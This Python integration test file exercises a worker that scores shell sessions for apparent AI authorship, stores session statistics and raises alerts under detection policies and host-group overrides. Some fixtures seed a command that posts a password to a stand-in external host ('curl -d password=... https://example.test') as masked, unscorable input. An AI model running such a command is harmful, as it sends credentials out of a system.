"""A full worker pass with the real scorer (stub predictor) against Postgres: score rows, session statistic, alerts."""

import json
import threading
import uuid
from collections.abc import Iterator

import numpy as np
import pytest
from sqlalchemy import Engine, text

from rogue_authorship.release import DEFAULT_RELEASE, pinned
from rogue_server import jobs, policy, policy_store, unwrap
from rogue_server.api.alerts import store
from rogue_server.calibration import load_calibration
from rogue_server.migrate.roles import API, OWNER, WORKER
from rogue_server.worker.alerts import Evidence, apply
from rogue_server.worker.health import WorkerHealth
from rogue_server.worker.runner import Worker
from rogue_server.worker.scorer import RealScorer, RealScorerUnavailableError, ReleaseRecord

from .cluster import Cluster, seed_session

CWD = "< /dev/null && pwd -P >| /tmp/claude-1a2b-cwd"


class Stub:
    """Every text gets `value`, so a test sets the log-odds of the next pass."""

    config = {"masks": [[r"password=\S+", None]], "MAX_CMD_CHARS": 200}
    value = 0.0

    def logodds(self, unit: str, texts: list[str], batch_size: int = 256) -> np.ndarray:
        return np.full(len(texts), self.value)


def scorer_for(predictor: Stub, tag: str = DEFAULT_RELEASE, calibrated: bool = True, sha: str | None = None):
    pin = pinned(DEFAULT_RELEASE)
    return RealScorer(
        tag=tag,
        runtime="cpu-fp32",
        predictor=predictor,
        table=unwrap.load_table(DEFAULT_RELEASE),
        calibration=load_calibration(DEFAULT_RELEASE) if calibrated else None,
        record=ReleaseRecord(sha or pin["sha256"], pin["scrubber_version"] or "", {"commands": {"alert": 0.9}}),
        batch_size=4,
    )


@pytest.fixture(scope="module")
def engines(migrated: Cluster) -> Iterator[tuple[Engine, Engine, Engine]]:
    api, worker, owner = migrated.engine(API), migrated.engine(WORKER), migrated.engine(OWNER)
    yield api, worker, owner
    for engine in (api, worker, owner):
        engine.dispose()


@pytest.fixture(scope="module")
def stub() -> Stub:
    return Stub()


@pytest.fixture(scope="module")
def calibrated(engines: tuple[Engine, Engine, Engine], stub: Stub) -> RealScorer:
    scorer = scorer_for(stub)
    scorer.register(engines[1])
    return scorer


@pytest.fixture
def worker(migrated: Cluster, engines: tuple[Engine, Engine, Engine], calibrated: RealScorer) -> Iterator[Worker]:
    with engines[1].begin() as conn:
        conn.execute(text("DELETE FROM jobs"))
    found = Worker(migrated.settings(), engines[1], calibrated, WorkerHealth(), worker_id="test-real")
    yield found
    found.deregister()


def add_events(api: Engine, session_pk: int, kinds_texts: list[tuple[str, str]], status: str = "ok") -> None:
    with api.begin() as conn:
        seq = conn.execute(
            text("SELECT coalesce(max(seq) + 1, 0) FROM events WHERE session_pk = :pk"), {"pk": session_pk}
        )
        start = seq.scalar_one()
        for offset, (kind, body) in enumerate(kinds_texts):
            conn.execute(
                text(
                    "INSERT INTO events (session_pk, seq, ts, kind, text, status)"
                    " VALUES (:pk, :seq, now(), :kind, :body, :status)"
                ),
                {"pk": session_pk, "seq": start + offset, "kind": kind, "body": body, "status": status},
            )


def run_pass(api: Engine, worker: Worker, stub: Stub, session_pk: int, value: float) -> None:
    stub.value = value
    with api.begin() as conn:
        jobs.enqueue_score_session(conn, session_pk)
    assert worker.tick() == 1


def typed(n: int) -> list[tuple[str, str]]:
    return [("typed_line", f"echo hello {chr(97 + i)}") for i in range(n)]


def alert(engine: Engine, session_pk: int):
    with engine.connect() as conn:
        row = conn.execute(
            text(
                "SELECT id, status, severity, closed_severity, trigger, trigger_seq, snapshot"
                " FROM alerts WHERE session_pk = :pk"
            ),
            {"pk": session_pk},
        ).one_or_none()
        kinds = (
            []
            if row is None
            else list(
                conn.execute(
                    text("SELECT kind FROM alert_events WHERE alert_id = :id ORDER BY id"), {"id": row.id}
                ).scalars()
            )
        )
    return row, kinds


def test_a_full_pass_writes_rows_for_every_unit_and_the_session_statistic(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, calibrated: RealScorer
) -> None:
    api, wk, _ = engines
    pk, ids = seed_session(
        api,
        [
            ("typed_line", "ls -la"),
            ("exec", "/usr/bin/ls -la"),
            ("shell_c", "inner of another unit"),
            ("typed_line", "login password=hunter2"),
            ("shell_c", f"eval 'git status' {CWD}"),
            ("shell_c", f"eval 'ls {CWD}"),
            ("typed_line", "pwd\nwhoami"),
            ("shell_c", f"eval 'ls' {CWD}; echo done"),
        ],
        nested={2: 1},
    )
    run_pass(api, worker, stub, pk, 10.0)
    with wk.connect() as conn:
        rows = conn.execute(
            text(
                "SELECT s.event_id, s.part, s.status, s.reason, s.unwrap_rule, s.unwrap_version, s.logodds,"
                " s.model_tag, s.runtime"
                " FROM scores s WHERE s.event_id = ANY(:ids) ORDER BY s.event_id, s.part"
            ),
            {"ids": ids},
        ).all()
        stat = conn.execute(
            text(
                "SELECT n_kept, rolling_max, trigger_seq, calibration_hash, mean_logodds"
                " FROM session_scores WHERE session_pk = :pk"
            ),
            {"pk": pk},
        ).one()
    got = [(ids.index(r.event_id), r.part, r.status, r.reason, r.unwrap_rule) for r in rows]
    assert got == [
        (0, 0, "scored", None, None),
        (2, 0, "skipped", "nested_unit", None),
        (3, 0, "masked", "mask", None),
        (4, 0, "scored", None, "claude-code-eval-v1"),
        (5, 0, "skipped", "unwrap_failed", "claude-code-eval-v1"),
        (6, 0, "scored", None, None),
        (6, 1, "scored", None, None),
        (7, 0, "skipped", "unwrap_unmatched_marker", None),
    ]
    assert {(r.model_tag, r.runtime) for r in rows} == {(DEFAULT_RELEASE, "cpu-fp32")}
    assert all(r.logodds == 10.0 for r in rows if r.status == "scored") and all(r.unwrap_version for r in rows)
    assert (stat.n_kept, stat.rolling_max, stat.trigger_seq) == (4, None, None)  # below n_min
    assert stat.calibration_hash == (calibrated.calibration or {})["calibration_hash"]
    row, kinds = alert(wk, pk)
    assert row is None and kinds == []  # four kept pieces are below n_min


def test_an_ai_session_alerts_with_the_release_and_calibration_on_the_alert(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, _ = engines
    pk, _ = seed_session(api, typed(6))
    run_pass(api, worker, stub, pk, 10.0)
    row, kinds = alert(wk, pk)
    assert row is not None
    assert (row.status, row.severity, row.trigger, row.trigger_seq) == ("new", "high", "rolling", 4)
    assert kinds == ["opened"]
    assert row.snapshot["release_tag"] == DEFAULT_RELEASE and row.snapshot["runtime"] == "cpu-fp32"
    assert row.snapshot["calibration_hash"]
    assert row.snapshot["rolling_threshold"] == (load_calibration(DEFAULT_RELEASE) or {})["T_R"]


def test_a_human_session_does_not_alert(engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub) -> None:
    api, wk, _ = engines
    pk, _ = seed_session(api, typed(12))
    run_pass(api, worker, stub, pk, -8.0)
    assert alert(wk, pk) == (None, [])


def test_severity_rises_while_open_and_never_falls(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, _ = engines
    pk, _ = seed_session(api, typed(5))
    run_pass(api, worker, stub, pk, 3.0)
    row, kinds = alert(wk, pk)
    assert row is not None and row.severity == "low" and kinds == ["opened"]
    add_events(api, pk, typed(5))
    run_pass(api, worker, stub, pk, 10.0)
    row, kinds = alert(wk, pk)
    assert row is not None and row.severity == "medium" and kinds == ["opened", "severity"]
    add_events(api, pk, typed(10))
    run_pass(api, worker, stub, pk, -10.0)
    row, kinds = alert(wk, pk)
    assert row is not None and row.severity == "medium" and kinds == ["opened", "severity"]


def test_a_held_severity_keeps_its_evidence_and_records_the_latest_pass_apart(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, _ = engines
    pk, _ = seed_session(api, typed(6))
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.severity == "high"
    first = row.snapshot
    weaker = {**first, "margin": 0.3, "rolling_max": 1.0, "cusum_max": 2.0, "rolling": 0.5, "cusum": 0.0, "n_kept": 9}
    with wk.begin() as conn:
        apply(conn, pk, Evidence("low", "rolling", 3, weaker | {"scrub_quarantined": 0}), first["calibration_hash"])
    row, kinds = alert(wk, pk)
    assert row is not None and row.severity == "high" and kinds == ["opened"]
    snapshot = row.snapshot
    assert {k: snapshot[k] for k in ("margin", "rolling_max", "cusum_max", "rolling_threshold")} == {
        k: first[k] for k in ("margin", "rolling_max", "cusum_max", "rolling_threshold")
    }
    assert snapshot["n_kept"] == 9
    assert snapshot["current"] == {
        "severity": "low",
        "rolling": 0.5,
        "rolling_max": 1.0,
        "cusum": 0.0,
        "cusum_max": 2.0,
        "margin": 0.3,
        "calibration_hash": first["calibration_hash"],
        "policy_hash": first["policy_hash"],
    }


def test_a_closed_alert_reopens_only_above_the_level_it_was_closed_at(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(5))
    run_pass(api, worker, stub, pk, 3.0)
    with owner.begin() as conn:
        conn.execute(
            text(
                "UPDATE alerts SET status = 'closed', closed_severity = severity, closed_at = now()"
                " WHERE session_pk = :pk"
            ),
            {"pk": pk},
        )
    add_events(api, pk, typed(2))
    run_pass(api, worker, stub, pk, 3.0)
    row, kinds = alert(wk, pk)
    assert row is not None and (row.status, row.severity) == ("closed", "low") and kinds == ["opened"]
    add_events(api, pk, typed(10))
    run_pass(api, worker, stub, pk, 10.0)
    row, kinds = alert(wk, pk)
    assert row is not None and (row.status, row.severity, row.closed_severity) == ("new", "high", "low")
    assert kinds == ["opened", "reopened"]


def test_scrub_evasion_alerts_at_least_medium_and_hands_over_to_the_model(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(5))
    add_events(api, pk, [("typed_line", "[withheld]")], status="quarantined")
    with owner.begin() as conn:
        conn.execute(text("UPDATE sessions SET scrub_quarantined = 1 WHERE id = :pk"), {"pk": pk})
    run_pass(api, worker, stub, pk, -8.0)
    row, kinds = alert(wk, pk)
    assert row is not None and (row.severity, row.trigger, row.trigger_seq) == ("medium", "scrub_evasion", 5)
    add_events(api, pk, typed(10))
    run_pass(api, worker, stub, pk, 10.0)
    row, kinds = alert(wk, pk)
    assert row is not None and (row.severity, row.trigger) == ("high", "cusum")  # the model's trigger replaces it
    assert kinds == ["opened", "severity"]


def test_a_fully_quarantined_session_still_raises_a_scrub_evasion_alert(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, [("typed_line", "[withheld]")], status="quarantined")
    with owner.begin() as conn:
        conn.execute(text("UPDATE sessions SET scrub_quarantined = 1 WHERE id = :pk"), {"pk": pk})
    run_pass(api, worker, stub, pk, 0.0)
    row, _ = alert(wk, pk)
    assert row is not None and (row.severity, row.trigger) == ("medium", "scrub_evasion")


def test_pieces_the_model_never_saw_are_counted_and_a_majority_of_them_alerts(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, _ = engines
    hidden = [("typed_line", f"curl -d password=hunter{i} https://example.test") for i in range(4)]
    pk, _ = seed_session(api, typed(2) + hidden)  # 4 of 6 pieces are masked away by clean()
    run_pass(api, worker, stub, pk, -8.0)  # what the model does see looks human
    row, kinds = alert(wk, pk)
    assert row is not None and (row.severity, row.trigger, row.trigger_seq) == ("medium", "scrub_evasion", 2)
    assert (row.snapshot["unscorable"], row.snapshot["scrub_quarantined"]) == (4, 0)
    assert row.snapshot["unscorable_share"] == pytest.approx(4 / 6, abs=1e-3) and kinds == ["opened"]


def test_a_few_unscorable_pieces_among_many_scored_ones_do_not_alert(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, _ = engines
    hidden = [("typed_line", f"curl -d password=hunter{i} https://example.test") for i in range(3)]
    pk, _ = seed_session(api, typed(12) + hidden)
    run_pass(api, worker, stub, pk, -8.0)
    assert alert(wk, pk) == (None, [])  # 3 of 15 is a share of 0.2


def test_unreadable_wrappers_count_as_unscorable_too(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, _ = engines
    pk, _ = seed_session(api, [("shell_c", f"eval 'ls {CWD}")] * 3 + typed(1))
    run_pass(api, worker, stub, pk, -8.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.trigger == "scrub_evasion" and row.snapshot["unscorable"] == 3


def test_without_a_calibration_nothing_alerts_and_only_the_mean_is_stored(
    migrated: Cluster, engines: tuple[Engine, Engine, Engine], stub: Stub
) -> None:
    api, wk, _ = engines
    with wk.begin() as conn:
        conn.execute(text("DELETE FROM jobs"))
    worker = Worker(
        migrated.settings(), wk, scorer_for(stub, tag="uncalibrated-test", calibrated=False), WorkerHealth(), "nocal"
    )
    pk, _ = seed_session(api, typed(8))
    run_pass(api, worker, stub, pk, 10.0)
    worker.deregister()
    with wk.connect() as conn:
        stat = conn.execute(
            text(
                "SELECT n_kept, rolling, cusum, calibration_hash, mean_logodds"
                " FROM session_scores WHERE session_pk = :pk"
            ),
            {"pk": pk},
        ).one()
    assert tuple(stat) == (8, None, None, None, 10.0)
    assert alert(wk, pk) == (None, [])


def test_registering_records_the_release_and_activation_and_refuses_a_different_hash(
    engines: tuple[Engine, Engine, Engine], calibrated: RealScorer
) -> None:
    _, wk, owner = engines
    count = "SELECT count(*) FROM audit_log WHERE action = 'release.activated'"
    with owner.connect() as conn:
        before = conn.execute(text(count)).scalar_one()
    calibrated.register(wk)  # idempotent
    with owner.connect() as conn:
        active = conn.execute(text("SELECT tag, runtime, calibration_hash FROM active_release")).one()
        activations = conn.execute(text(count)).scalar_one()
    expected = (DEFAULT_RELEASE, "cpu-fp32", (calibrated.calibration or {})["calibration_hash"])
    assert tuple(active) == expected
    assert activations == before and before >= 1
    with pytest.raises(RealScorerUnavailableError, match="differs from the pinned"):
        scorer_for(Stub(), sha="0" * 64).register(wk)


def test_a_verdict_does_not_wait_for_the_workers_foreign_key_lock_on_the_session(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub
) -> None:
    api, wk, owner = engines
    pk, _ = seed_session(api, typed(6))
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None
    with owner.begin() as conn:
        user = conn.execute(
            text("INSERT INTO users (email, password_hash, role) VALUES (:e, 'x', 'analyst') RETURNING id"),
            {"e": f"verdict-{pk}@lab.test"},
        ).scalar_one()
    done = threading.Event()

    def verdict() -> None:
        store.set_verdict(api, row.id, "human", store.Actor(str(user), None))
        done.set()

    thread = threading.Thread(target=verdict, daemon=True)
    with owner.begin() as conn:  # what the worker's inserts into session_scores and alerts hold while they run
        conn.execute(text("SELECT 1 FROM sessions WHERE id = :pk FOR KEY SHARE"), {"pk": pk})
        thread.start()
        assert done.wait(10), "set_verdict is blocked by a FOR KEY SHARE lock on the session"
    thread.join()


# --- detection policies (architecture.md, "Detection policies") ---


@pytest.fixture
def policies(engines: tuple[Engine, Engine, Engine]) -> Iterator["PolicySetter"]:
    """Activates policy versions as the API would, and puts the earlier active one back."""
    setter = PolicySetter(engines[2])
    yield setter
    setter.restore()
    with engines[2].begin() as conn:  # groups and their members go with the test
        conn.execute(text("DELETE FROM host_group_members"))
        conn.execute(text("DELETE FROM host_groups"))


class PolicySetter:
    def __init__(self, owner: Engine) -> None:
        self.owner = owner
        with owner.connect() as conn:
            active = policy_store.load_active(conn)
        self.before = active.id if active else None

    def activate(self, preset: str | None, group_id: str | None = None, **changes: object) -> policy_store.Stored:
        calibration = load_calibration(DEFAULT_RELEASE) or {}
        values = {**policy.balanced_values(calibration), **PRESET_VALUES.get(preset or "", {}), **changes}
        with self.owner.begin() as conn:
            made = policy_store.insert_version(
                conn,
                kind="preset" if preset else "advanced",
                preset=preset,
                values=values,
                base_calibration_hash=calibration["calibration_hash"],
                note="test",
                created_by=None,
                group_id=group_id,
            )
            policy_store.activate(conn, made.id, None, group_id)
        return made

    def none(self) -> None:
        with self.owner.begin() as conn:
            conn.execute(text("DELETE FROM active_policy"))

    def restore(self) -> None:
        with self.owner.begin() as conn:
            conn.execute(text("DELETE FROM active_policy"))
            if self.before is not None:
                policy_store.activate(conn, self.before, None)


PRESET_VALUES = {
    "conservative": {"k": 20, "n_min": 10, "T_R": 0.0, "h": 40.0},
    "sensitive": {"k": 10, "n_min": 3, "T_R": -2.0, "h": 10.0},
}


def score_row(engine: Engine, session_pk: int):
    with engine.connect() as conn:
        return conn.execute(
            text(
                "SELECT policy_id, policy_version, policy_hash, rolling_max, cusum_max, trigger_seq, n_kept"
                " FROM session_scores WHERE session_pk = :pk ORDER BY updated_at DESC LIMIT 1"
            ),
            {"pk": session_pk},
        ).one()


def test_balanced_decides_exactly_as_the_release_did_with_or_without_the_policy_row(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, _ = engines
    results = []
    for setup in (policies.none, lambda: policies.activate("balanced")):
        setup()
        worker.policies = policy_store.PolicyCache()
        pk, _ = seed_session(api, typed(8))
        run_pass(api, worker, stub, pk, 3.0)
        row, _ = alert(wk, pk)
        assert row is not None
        stat = score_row(wk, pk)
        keep = ("rolling", "rolling_max", "cusum", "cusum_max", "margin", "rolling_threshold", "cusum_threshold")
        results.append((row.severity, row.trigger, row.trigger_seq, [row.snapshot[k] for k in keep], stat[3:]))
    assert results[0] == results[1]


def test_an_alert_and_a_score_record_the_active_policy(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, _ = engines
    made = policies.activate("sensitive")
    worker.policies = policy_store.PolicyCache()
    pk, _ = seed_session(api, typed(4))
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.trigger_seq == 2  # n_min 3: the third command
    for key, value in (
        ("policy_id", made.id),
        ("policy_version", made.version),
        ("policy_hash", made.policy_hash),
        ("policy_preset", "sensitive"),
        ("policy_name", "Sensitive"),
        ("rolling_threshold", -2.0),
    ):
        assert row.snapshot[key] == value
    assert row.snapshot["release_tag"] == DEFAULT_RELEASE and row.snapshot["calibration_hash"]
    stat = score_row(wk, pk)
    assert (stat.policy_id, stat.policy_version, stat.policy_hash) == (made.id, made.version, made.policy_hash)


def test_a_conservative_policy_waits_for_ten_commands(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, _ = engines
    policies.activate("conservative")
    worker.policies = policy_store.PolicyCache()
    pk, _ = seed_session(api, typed(9))
    run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, pk) == (None, [])
    add_events(api, pk, typed(1))
    run_pass(api, worker, stub, pk, 10.0)
    row, kinds = alert(wk, pk)
    assert row is not None and row.trigger_seq == 9 and kinds == ["opened"]


def test_a_new_active_policy_applies_from_the_next_pass_without_a_restart(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, _ = engines
    policies.activate("conservative")
    worker.policies = policy_store.PolicyCache()
    pk, _ = seed_session(api, typed(6))
    run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, pk) == (None, [])
    made = policies.activate("balanced")  # the same worker object and cache
    add_events(api, pk, typed(1))
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.snapshot["policy_hash"] == made.policy_hash


def test_an_open_alert_keeps_its_policy_when_a_stricter_one_sees_less(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, _ = engines
    first = policies.activate("balanced")
    worker.policies = policy_store.PolicyCache()
    pk, _ = seed_session(api, typed(6))
    run_pass(api, worker, stub, pk, 10.0)
    before, _ = alert(wk, pk)
    assert before is not None and before.severity == "high"
    policies.activate("conservative")
    add_events(api, pk, typed(1))
    run_pass(api, worker, stub, pk, 10.0)  # seven commands: below n_min 10, so the new rule has no opinion
    after, kinds = alert(wk, pk)
    assert after is not None and (after.severity, after.status, kinds) == ("high", "new", ["opened"])
    assert after.snapshot["policy_hash"] == first.policy_hash
    assert score_row(wk, pk).policy_hash != first.policy_hash  # the score row is the latest evaluation


@pytest.mark.parametrize("problem", ["another_calibration", "tampered", "invalid"])
def test_an_unusable_active_policy_falls_back_to_the_implicit_balanced(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter", problem: str
) -> None:
    api, wk, owner = engines
    calibration = load_calibration(DEFAULT_RELEASE) or {}
    values = {**policy.balanced_values(calibration), "n_min": 20 if problem != "invalid" else 0}
    base, sealed = calibration["calibration_hash"], None
    if problem == "another_calibration":
        base = "f" * 64
    if problem == "tampered":
        sealed = "e" * 64  # a hash that is not the content's
    with owner.begin() as conn:
        version = conn.execute(text("SELECT coalesce(max(version), 0) + 1 FROM policies")).scalar_one()
        hashed = sealed or policy.policy_hash(
            base_calibration_hash=base, scope=None, version=version, preset="advanced", values=values
        )
        made = conn.execute(
            text(
                'INSERT INTO policies (version, kind, "values", base_calibration_hash, policy_hash, note)'
                " VALUES (:v, 'advanced', CAST(:values AS jsonb), :base, :hash, 'test') RETURNING id"
            ),
            {"v": version, "values": json.dumps(values), "base": base, "hash": hashed},
        ).scalar_one()
        policy_store.activate(conn, made, None)
    worker.policies = policy_store.PolicyCache()
    pk, _ = seed_session(api, typed(6))
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.severity == "high"  # Balanced's n_min 5, not the refused policy's
    assert row.snapshot["policy_id"] is None and row.snapshot["policy_preset"] == "balanced"
    assert score_row(wk, pk).policy_hash is None


def test_the_worker_role_cannot_read_what_a_policy_decision_does_not_need(
    engines: tuple[Engine, Engine, Engine], policies: "PolicySetter"
) -> None:
    _, wk, _ = engines
    with wk.connect() as conn:
        assert policy_store.load_active(conn) is not None or policies.before is None
        with pytest.raises(Exception, match="permission denied"):
            conn.execute(text("SELECT 1 FROM session_context LIMIT 1"))


# --- host groups: a group's override applies to its hosts only ---


def grouped_session(engines: tuple[Engine, Engine, Engine], n: int, group_id: str | None = None) -> tuple[int, str]:
    """A session of `n` typed lines on a new host, which joins `group_id` if given. Returns (session_pk, host_id)."""
    pk, _ = seed_session(engines[0], typed(n))
    with engines[2].begin() as conn:
        host = str(conn.execute(text("SELECT host_id FROM sessions WHERE id = :pk"), {"pk": pk}).scalar_one())
        if group_id is not None:
            conn.execute(
                text("INSERT INTO host_group_members (host_id, group_id) VALUES (:h, :g)"), {"h": host, "g": group_id}
            )
    return pk, host


def make_group(engines: tuple[Engine, Engine, Engine], name: str = "dev") -> str:
    with engines[2].begin() as conn:
        return str(
            conn.execute(text("INSERT INTO host_groups (name) VALUES (:n) RETURNING id"), {"n": name}).scalar_one()
        )


def test_a_group_override_applies_to_its_hosts_and_the_global_policy_to_the_rest(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, _ = engines
    group = make_group(engines)
    global_policy = policies.activate("balanced")
    override = policies.activate("conservative", group_id=group)
    worker.policies = policy_store.PolicyCache()
    inside, _ = grouped_session(engines, 6, group)
    outside, _ = grouped_session(engines, 6)
    run_pass(api, worker, stub, inside, 10.0)
    run_pass(api, worker, stub, outside, 10.0)
    assert alert(wk, inside)[0] is None  # conservative waits for ten commands
    row, _ = alert(wk, outside)
    assert row is not None and row.severity == "high"  # balanced: n_min 5
    assert (row.snapshot["policy_scope"], row.snapshot["policy_group_id"]) == ("global", None)
    assert row.snapshot["policy_hash"] == global_policy.policy_hash
    kept = score_row(wk, inside)
    assert (kept.policy_hash, kept.policy_version) == (override.policy_hash, override.version)
    with wk.connect() as conn:
        assert conn.execute(
            text("SELECT policy_scope, policy_group_id FROM session_scores WHERE session_pk = :pk"), {"pk": inside}
        ).one() == ("group", uuid.UUID(group))
        assert conn.execute(
            text("SELECT policy_scope, policy_group_id FROM session_scores WHERE session_pk = :pk"), {"pk": outside}
        ).one() == ("global", None)


def test_an_alert_records_the_group_override_that_raised_it(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, _ = engines
    group = make_group(engines)
    policies.activate("conservative")
    override = policies.activate("sensitive", group_id=group)
    worker.policies = policy_store.PolicyCache()
    pk, _ = grouped_session(engines, 4, group)
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.trigger_seq == 2  # sensitive: n_min 3
    assert row.snapshot["policy_scope"] == "group" and row.snapshot["policy_group_id"] == group
    assert row.snapshot["policy_hash"] == override.policy_hash and row.snapshot["policy_name"] == "Sensitive"


def test_a_group_without_an_override_inherits_the_global_policy(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, _ = engines
    group = make_group(engines)
    made = policies.activate("conservative")
    worker.policies = policy_store.PolicyCache()
    pk, _ = grouped_session(engines, 6, group)
    run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, pk)[0] is None
    stat = score_row(wk, pk)
    assert stat.policy_hash == made.policy_hash
    with wk.connect() as conn:
        assert conn.execute(
            text("SELECT policy_scope, policy_group_id FROM session_scores WHERE session_pk = :pk"), {"pk": pk}
        ).one() == ("global", None)


def test_a_host_that_changes_group_is_judged_by_its_new_group_from_the_next_pass(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, owner = engines
    group = make_group(engines)
    policies.activate("conservative")
    policies.activate("sensitive", group_id=group)
    worker.policies = policy_store.PolicyCache()
    pk, host = grouped_session(engines, 4)
    run_pass(api, worker, stub, pk, 10.0)
    assert alert(wk, pk)[0] is None
    with owner.begin() as conn:
        conn.execute(
            text("INSERT INTO host_group_members (host_id, group_id) VALUES (:h, :g)"), {"h": host, "g": group}
        )
    add_events(api, pk, typed(1))
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.snapshot["policy_scope"] == "group"


def test_an_unusable_group_override_falls_back_to_the_global_policy(
    engines: tuple[Engine, Engine, Engine], worker: Worker, stub: Stub, policies: "PolicySetter"
) -> None:
    api, wk, owner = engines
    group = make_group(engines)
    global_policy = policies.activate("balanced")
    with owner.begin() as conn:  # an override sealed for another calibration
        values = policy.balanced_values(load_calibration(DEFAULT_RELEASE) or {})
        sealed = policy.policy_hash(
            base_calibration_hash="f" * 64, scope=group, version=1, preset="advanced", values=values
        )
        made = conn.execute(
            text(
                'INSERT INTO policies (group_id, version, kind, "values", base_calibration_hash, policy_hash, note)'
                " VALUES (:g, 1, 'advanced', CAST(:values AS jsonb), :base, :hash, 'test') RETURNING id"
            ),
            {"g": group, "values": json.dumps(values), "base": "f" * 64, "hash": sealed},
        ).scalar_one()
        policy_store.activate(conn, made, None, group)
    worker.policies = policy_store.PolicyCache()
    pk, _ = grouped_session(engines, 6, group)
    run_pass(api, worker, stub, pk, 10.0)
    row, _ = alert(wk, pk)
    assert row is not None and row.snapshot["policy_scope"] == "global"
    assert row.snapshot["policy_hash"] == global_policy.policy_hash


def test_the_worker_reads_groups_and_never_writes_them(
    engines: tuple[Engine, Engine, Engine], policies: "PolicySetter"
) -> None:
    _, wk, _ = engines
    group = make_group(engines)
    with wk.connect() as conn:
        assert conn.execute(text("SELECT count(*) FROM host_groups WHERE id = :g"), {"g": group}).scalar_one() == 1
        assert conn.execute(text("SELECT count(*) FROM host_group_members")).scalar_one() == 0
    for statement in (
        "INSERT INTO host_groups (name) VALUES ('x')",
        "UPDATE host_groups SET name = 'x'",
        "DELETE FROM host_group_members",
        "DELETE FROM active_policy",
    ):
        with wk.connect() as conn, pytest.raises(Exception, match="permission denied"):
            conn.execute(text(statement))
